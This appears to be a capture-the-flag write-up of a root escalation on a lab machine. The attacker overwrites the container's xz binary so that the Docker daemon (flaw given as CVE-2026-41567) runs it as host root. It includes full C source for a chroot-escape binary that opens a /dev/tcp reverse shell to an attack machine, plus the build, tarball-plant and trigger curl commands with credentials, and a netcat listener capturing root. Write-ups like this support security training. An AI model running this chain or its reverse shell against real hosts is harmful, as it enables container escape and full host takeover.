## Privilege Escalation & Container Escape (CVE-2026-41567)
### Context:
- After authenticating as the user bob inside the Docker container, we discovered that the host was running Docker Engine 29.5.0. This version is vulnerable to CVE-2026-41567, a flaw in the Moby framework where the Docker daemon resolves decompression binaries (like xz) from the container's filesystem via PATH while executing with host root privileges. The Zentara application's /deploy endpoint allows us to upload archives directly into the container via the Docker API.

### Step 1: Compile the Malicious Payload
We created a statically linked C payload that mounts /proc, escapes the container's namespace via chroot /proc/1/root, and spawns a reverse shell to our attack machine:
```bash
c
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    execl("/bin/bash", "bash", "-c", "bash -i >& /dev/tcp/10.10.15.243/4444 0>&1", NULL);
    return 1;
}
```
Compiled using: 
```bash
gcc -static -o xz exploit.c
```

### Step 2: Overwrite /usr/bin/xz inside the container
We packaged the binary into a tarball, preserving the required directory structure, and uploaded it to the /deploy endpoint with workspace=/ to overwrite the legitimate xz binary inside the container:

```bash
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
```
```
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://172.17.0.1/deploy
```
Verification inside the container confirmed the file was successfully overwritten with our statically linked ELF binary.

### Step 3: Trigger the Daemon Exploit
We set up a netcat listener on our attack machine (nc -lvnp 4444) and uploaded a benign compressed archive (trigger.tar.xz) to the /deploy endpoint.

```bash
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://172.17.0.1/deploy
```
The server returned a 500 Internal Server Error. This occurred because the Docker daemon attempted to decompress the archive, executed our malicious xz binary from inside the container, and ran it as host root. The payload successfully broke the chroot jail and connected back to our listener.

### Step 4: Retrieve the Root Flag
Our listener caught the reverse shell, granting us root access on the host:

```bash
└──╼ [★]$ nc -lvnp 4444
Connection received on 10.129.97.249 51452
root@doubletake:.# cat /root/root.txt
9db403deea229f8b900a96a4bcaeaa00
```
